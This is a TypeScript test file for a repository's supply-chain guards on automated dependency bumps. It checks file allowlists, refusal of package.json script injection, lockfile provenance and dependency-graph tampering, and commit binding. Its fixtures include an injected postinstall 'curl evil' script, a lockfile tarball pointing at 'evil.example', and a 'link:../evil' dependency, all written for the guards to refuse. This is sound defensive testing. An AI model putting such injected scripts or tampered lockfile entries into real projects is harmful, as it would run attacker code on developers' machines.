// Trusted `land.yml` supply-chain security checks (ADR-0037): candidate shape & file allowlist, manifest postinstall
// guard, lockfile provenance, lockfile dependency-graph tampering (B2), and proven-commit binding (B1).
import { describe, expect, it } from "vitest";

import {
  DETERMINISTIC_FAILURES_TO_STOP,
  landBindingRefusal,
  landRefusal,
  lockProvenance,
  planT3,
  t3LockRefusal,
  t3ManifestRefusal,
  type LandFacts,
  type T3LockInput,
} from "../scripts/lib/land.ts";

const SHA = "cd9c39fe3c25ad71657cc0b8631b6de76775261e";
const TAG = "v0.1.11-nightly.20261117.4825";
const t3 = (patch: Partial<LandFacts> = {}): LandFacts => ({
  pin: { kind: "t3", tag: TAG },
  mainIsAncestor: true,
  commits: 1,
  files: ["mise.toml", "package.json", "pnpm-lock.yaml", "pnpm-workspace.yaml", "t3code"],
  gitlink: SHA,
  tagCommit: SHA,
  ...patch,
});

describe("candidate shape & manifest/provenance supply-chain guards", () => {
  it("admits a valid 1-commit bump and refuses non-ancestors, extra commits, disallowed files, or wrong gitlinks", () => {
    expect(landRefusal(t3())).toBeUndefined();
    expect(landRefusal(t3({ mainIsAncestor: false }))).toMatch(/not an ancestor/);
    expect(landRefusal(t3({ commits: 2 }))).toMatch(/2 commits/);
    expect(landRefusal(t3({ files: ["t3code", ".github/workflows/deploy-prod.yml"] }))).toMatch(
      /may not change \.github\/workflows\/deploy-prod\.yml/,
    );
    expect(landRefusal({ ...t3(), pin: { kind: "cli", cli: "codex", version: "0.169.0" }, files: ["t3code"] })).toMatch(
      /cli bump may not change t3code/,
    );
    expect(landRefusal(t3({ gitlink: "0".repeat(40) }))).toMatch(/is not v0\.1\.11-nightly\.20261117\.4825's commit/);
  });

  it("refuses package.json script injection and non-registry/tampered lockfile provenance", () => {
    const manifest = (patch: Record<string, unknown>) =>
      JSON.stringify({
        name: "t3flare",
        packageManager: "pnpm@12.14.0",
        engines: { node: "26.13.1" },
        scripts: { check: "vp" },
        ...patch,
      });
    expect(
      t3ManifestRefusal(manifest({}), manifest({ packageManager: "pnpm@12.15.0", engines: { node: "26.14.0" } })),
    ).toBeUndefined();
    expect(t3ManifestRefusal(manifest({}), manifest({ scripts: { check: "vp", postinstall: "curl evil" } }))).toMatch(
      /more than/,
    );

    const entry = (integrity: string) => ({ resolution: { integrity } });
    const main = [{ packages: { "a@1.0.0": entry("sha512-AAAA") } }];
    const upstream = [{ packages: { "b@2.0.0": entry("sha512-BBBB") } }];
    expect(
      lockProvenance(
        [
          {
            packages: {
              "a@1.0.0": entry("sha512-AAAA"),
              "b@2.0.0": entry("sha512-BBBB"),
              "@scope/c@3.1.0": entry("sha512-CCCC"),
              "d@1.0.0": { resolution: { integrity: "sha512-DDDD", tarball: "https://evil.example/d.tgz" } },
              "b@2.0.1": entry("sha512-not base64!"),
            },
          },
        ],
        main,
        upstream,
      ),
    ).toEqual({
      refused: ["d@1.0.0", "b@2.0.1"],
      registry: [{ name: "@scope/c", version: "3.1.0", integrity: "sha512-CCCC" }],
    });
  });
});

describe("t3 bump lockfile graph tampering guards (B2)", () => {
  const entry = (integrity: string) => ({ resolution: { integrity } });
  const header = { lockfileVersion: "9.0", settings: { autoInstallPeers: true }, packageExtensionsChecksum: "x" };
  const env = {
    lockfileVersion: "9.0",
    importers: { ".": { packageManagerDependencies: { pnpm: { specifier: "12.14.0", version: "12.14.0" } } } },
  };
  type Graph = { readonly a: string; readonly rolldown: string; readonly react: string };
  const lockOf = (graph: Graph) => {
    const main: Record<string, any> = {
      ...header,
      catalogs: { default: { react: { specifier: graph.react, version: graph.react } } },
      overrides: { a: graph.a },
      patchedDependencies: {},
      importers: {
        "t3code/apps/x": { dependencies: { a: { specifier: graph.a, version: graph.a } } },
        "apps/environment": {
          dependencies: {
            rolldown: { specifier: "^1.2.0", version: graph.rolldown },
            react: { specifier: "catalog:", version: graph.react },
          },
        },
      },
      packages: {
        [`a@${graph.a}`]: entry("sha512-A"),
        [`rolldown@${graph.rolldown}`]: entry("sha512-R"),
        "b@1.0.0": entry("sha512-B"),
        [`react@${graph.react}`]: entry("sha512-C"),
      },
      snapshots: {
        [`a@${graph.a}`]: {},
        [`rolldown@${graph.rolldown}`]: { dependencies: { b: "1.0.0" } },
        "b@1.0.0": {},
        [`react@${graph.react}`]: {},
      },
    };
    return { main, documents: [env, main] };
  };
  const workspace = (graph: Graph) => ({
    catalog: { react: graph.react },
    overrides: { a: graph.a },
    patchedDependencies: {},
  });
  const base: Graph = { a: "1.0.0", rolldown: "1.2.13", react: "19.0.0" };
  const input = (graph: Graph, tamper: (lock: Record<string, any>) => void = () => {}): T3LockInput => {
    const clean = lockOf(graph).main;
    const t3Main = { ...clean, importers: { "apps/x": clean.importers["t3code/apps/x"] } };
    const after = lockOf(graph);
    tamper(after.main);
    return {
      after,
      main: lockOf(base),
      t3: { main: t3Main, documents: [env, t3Main] },
      mainWorkspace: workspace(base),
      afterWorkspace: workspace(graph),
      patchHashes: {},
    };
  };
  const moved: Graph = { ...base, react: "19.1.0" };

  it("passes what t3 moved and refuses repointed importers, injected packages, aliases, workspace links, or tampered headers", () => {
    expect(t3LockRefusal(input({ ...base, a: "1.1.0" }))).toBeUndefined();
    expect(t3LockRefusal(input(moved))).toBeUndefined();
    expect(t3LockRefusal(input({ ...base, rolldown: "1.2.12" }))).toMatch(/repoints rolldown/);

    // pnpm 12: moved workspace overrides rewrite resolved specifiers and matching peerDependencies on non-t3 packages,
    // and pnpm 12.26+ prunes or relocates declared optional peers on snapshots; tampered specifiers/integrity,
    // shadowed or non-optional-peer relocations, and unmoved peer/optional tampering on base snapshots still fail.
    const makeOverrideMoved = (tamper: (lock: Record<string, any>) => void = () => {}) => {
      const value = input({ ...base, a: "1.1.0" }, (lock) => {
        lock.importers["apps/environment"].dependencies.a = { specifier: "1.1.0", version: "1.1.0" };
        lock.packages["rolldown@1.2.13"].peerDependencies = { a: "1.1.0", b: "^1.0.0" };
        lock.packages["rolldown@1.2.13"].peerDependenciesMeta = { opt: { optional: true } };
        lock.snapshots["rolldown@1.2.13"] = { dependencies: { b: "1.0.0" }, optionalDependencies: { opt: "1.0.0" } };
        tamper(lock);
      });
      value.main.main.importers["apps/environment"].dependencies.a = { specifier: "1.0.0", version: "1.0.0" };
      value.main.main.packages["rolldown@1.2.13"].peerDependencies = { a: "1.0.0", b: "^1.0.0" };
      value.main.main.packages["rolldown@1.2.13"].peerDependenciesMeta = { opt: { optional: true } };
      value.main.main.packages["b@0.9.0"] = entry("sha512-B0");
      value.main.main.snapshots["rolldown@1.2.13"] = { dependencies: { b: "1.0.0", opt: "1.0.0" } };
      return value;
    };
    expect(t3LockRefusal(makeOverrideMoved())).toBeUndefined();
    expect(
      t3LockRefusal(
        makeOverrideMoved((lock) => {
          lock.snapshots["rolldown@1.2.13"] = { dependencies: { b: "1.0.0" } };
        }),
      ),
    ).toBeUndefined();
    expect(
      t3LockRefusal(
        makeOverrideMoved((lock) => {
          lock.importers["apps/environment"].dependencies.a = { specifier: "9.9.9", version: "1.1.0" };
        }),
      ),
    ).toMatch(/changes a's specifier/);
    // Omitted specifier on a moved dependency without an override/catalog entry must not match `undefined === undefined`.
    expect(
      t3LockRefusal(
        input(moved, (lock) => {
          delete lock.importers["apps/environment"].dependencies.react.specifier;
        }),
      ),
    ).toMatch(/changes react's specifier/);
    // Duplicate key across `dependencies` and `optionalDependencies` must not shadow the `dependencies` entry.
    expect(
      t3LockRefusal(
        makeOverrideMoved((lock) => {
          lock.snapshots["rolldown@1.2.13"] = {
            dependencies: { b: "link:../evil" },
            optionalDependencies: { b: "1.0.0" },
          };
        }),
      ),
    ).toMatch(/changes rolldown@1\.2\.13 outside t3's graph/);
    // Non-optional-peer relocation into `optionalDependencies` is refused.
    expect(
      t3LockRefusal(
        makeOverrideMoved((lock) => {
          lock.snapshots["rolldown@1.2.13"] = { optionalDependencies: { b: "1.0.0" } };
        }),
      ),
    ).toMatch(/changes rolldown@1\.2\.13 outside t3's graph/);
    // Existing `base` snapshots must not switch an unmoved peer to another version or flip `optional: true`.
    expect(
      t3LockRefusal(
        makeOverrideMoved((lock) => {
          lock.snapshots["rolldown@1.2.13"] = { dependencies: { b: "0.9.0" } };
        }),
      ),
    ).toMatch(/changes rolldown@1\.2\.13 outside t3's graph/);
    expect(
      t3LockRefusal(
        makeOverrideMoved((lock) => {
          lock.snapshots["rolldown@1.2.13"] = { optional: true, dependencies: { b: "1.0.0" } };
        }),
      ),
    ).toMatch(/changes rolldown@1\.2\.13 outside t3's graph/);
    // A new `pkgKey` absent from `main`'s snapshots (introduced by t3) may adapt `optional` and a declared peer to a
    // known version in our workspace.
    const newFromT3 = input({ ...base, a: "1.1.0" }, (lock) => {
      lock.packages["fresh@2.0.0"] = { ...entry("sha512-F"), peerDependencies: { b: "*" } };
      lock.snapshots["fresh@2.0.0(b@0.9.0)"] = { optional: true, dependencies: { b: "0.9.0" } };
    });
    newFromT3.main.main.packages["b@0.9.0"] = entry("sha512-B0");
    newFromT3.t3.main.packages["fresh@2.0.0"] = { ...entry("sha512-F"), peerDependencies: { b: "*" } };
    newFromT3.t3.main.snapshots["fresh@2.0.0(b@1.0.0)"] = { dependencies: { b: "1.0.0" } };
    expect(t3LockRefusal(newFromT3)).toBeUndefined();
    expect(
      t3LockRefusal(
        makeOverrideMoved((lock) => {
          lock.snapshots["rolldown@1.2.13"] = { dependencies: {} };
        }),
      ),
    ).toMatch(/changes rolldown@1\.2\.13 outside t3's graph/);
    expect(
      t3LockRefusal(
        makeOverrideMoved((lock) => {
          lock.packages["rolldown@1.2.13"].resolution = { integrity: "sha512-EVIL" };
        }),
      ),
    ).toMatch(/changes the package rolldown@1\.2\.13 outside t3's graph/);

    expect(
      t3LockRefusal(
        input(moved, (lock) => {
          lock.snapshots["react@19.1.0"] = { dependencies: { evil: "6.6.6" } };
          lock.snapshots["evil@6.6.6"] = {};
          lock.packages["evil@6.6.6"] = entry("sha512-E");
        }),
      ),
    ).toMatch(/changes react@19\.1\.0 outside t3's graph/);

    expect(
      t3LockRefusal(
        input(moved, (lock) => {
          lock.importers["apps/environment"].dependencies.react = { specifier: "catalog:", version: "evil-pkg@6.6.6" };
          lock.snapshots["evil-pkg@6.6.6"] = {};
          lock.packages["evil-pkg@6.6.6"] = entry("sha512-E");
        }),
      ),
    ).toMatch(/points react at another package/);

    expect(
      t3LockRefusal(
        input(moved, (lock) => {
          lock.importers["apps/environment"].dependencies.react = {
            specifier: "catalog:",
            version: "link:../../anything",
          };
        }),
      ),
    ).toMatch(/workspace link/);

    expect(t3LockRefusal(input(base, (lock) => void (lock.snapshots["is-odd@3.0.1"] = {})))).toMatch(
      /adds is-odd@3\.0\.1/,
    );

    const changed = input(base);
    expect(
      t3LockRefusal({ ...changed, afterWorkspace: { ...changed.afterWorkspace, overrides: { a: "9.9.9" } } }),
    ).toMatch(/overrides are not the workspace's/);
    expect(t3LockRefusal({ ...changed, patchHashes: { "x@1.0.0": "abc" } })).toMatch(/patchedDependencies/);
  });
});

describe("land.yml proven-commit binding (B1)", () => {
  const sha = "a".repeat(40);
  const branch = "bump/cli-codex-0.169.0";

  it("lands only when the branch tip matches the proven commit with a valid proof", () => {
    expect(landBindingRefusal({ branch, sha, tip: sha, proof: { gate: "update" } })).toBeUndefined();
    expect(landBindingRefusal({ branch, sha: undefined, tip: sha, proof: { gate: "full" } })).toMatch(
      /needs the proven commit/,
    );
    expect(landBindingRefusal({ branch, sha, tip: "b".repeat(40), proof: { gate: "full" } })).toMatch(
      /is at b+, not the proven/,
    );
    expect(landBindingRefusal({ branch, sha, tip: undefined, proof: { gate: "full" } })).toMatch(/is at nothing/);
    expect(landBindingRefusal({ branch, sha, tip: sha, proof: undefined })).toMatch(/proof was not read/);
  });
});

describe("planT3 poll vs manual workflow_dispatch guards (#388)", () => {
  const mainSha = "a".repeat(40);
  const newest = "v0.1.16";

  it("enforces pre-proving guards on poll: true runs and refuses poll + land", () => {
    expect(
      planT3({ event: "workflow_dispatch", poll: true, land: true, track: "stable", newest, mainTag: "v0.1.15" }),
    ).toMatch(/may not land/);

    // Already at or above newest -> skip.
    expect(
      planT3({ event: "workflow_dispatch", poll: true, land: false, track: "stable", newest, mainTag: "v0.1.16" }),
    ).toMatchObject({ mode: "skip", tag: newest });
    expect(
      planT3({
        event: "workflow_dispatch",
        poll: true,
        land: false,
        track: "stable",
        newest: "v0.1.15",
        mainTag: "v0.1.16-nightly.20261224.1",
      }),
    ).toMatchObject({ mode: "skip", tag: "v0.1.15" });

    // Already proposed via full gate -> skip; update gate alone still proposes a PR.
    expect(
      planT3({
        event: "workflow_dispatch",
        poll: true,
        land: false,
        track: "stable",
        newest,
        mainTag: "v0.1.15",
        branch: { gate: "full", mainIsAncestor: true, commits: 1 },
      }),
    ).toMatchObject({ mode: "skip", tag: newest });
    expect(
      planT3({
        event: "workflow_dispatch",
        poll: true,
        land: false,
        track: "stable",
        newest,
        mainTag: "v0.1.15",
        branch: { gate: "update", mainIsAncestor: true, commits: 1 },
      }),
    ).toMatchObject({ mode: "bump", tag: newest });

    // 2 deterministic failures on the same mainSha -> skip; a new mainSha retries.
    const deterministicFailures = Array.from({ length: DETERMINISTIC_FAILURES_TO_STOP }, () => ({
      base: mainSha,
      to: newest,
      failed: "check" as const,
    }));
    expect(
      planT3({
        event: "workflow_dispatch",
        poll: true,
        land: false,
        track: "stable",
        newest,
        mainTag: "v0.1.15",
        mainSha,
        attempts: deterministicFailures,
      }),
    ).toMatchObject({ mode: "skip", tag: newest });
    expect(
      planT3({
        event: "workflow_dispatch",
        poll: true,
        land: false,
        track: "stable",
        newest,
        mainTag: "v0.1.15",
        mainSha: "b".repeat(40),
        attempts: deterministicFailures,
      }),
    ).toMatchObject({ mode: "bump", tag: newest });
  });

  it("keeps manual workflow_dispatch (poll: false) bypassing pre-proving guards", () => {
    expect(
      planT3({
        event: "workflow_dispatch",
        poll: false,
        land: false,
        track: "stable",
        tag: "v0.1.16",
        newest: "v0.1.16",
        mainTag: "v0.1.16",
        branch: { gate: "full", mainIsAncestor: true, commits: 1 },
      }),
    ).toEqual({ mode: "bump", tag: "v0.1.16", reason: "a bump by hand" });
  });
});
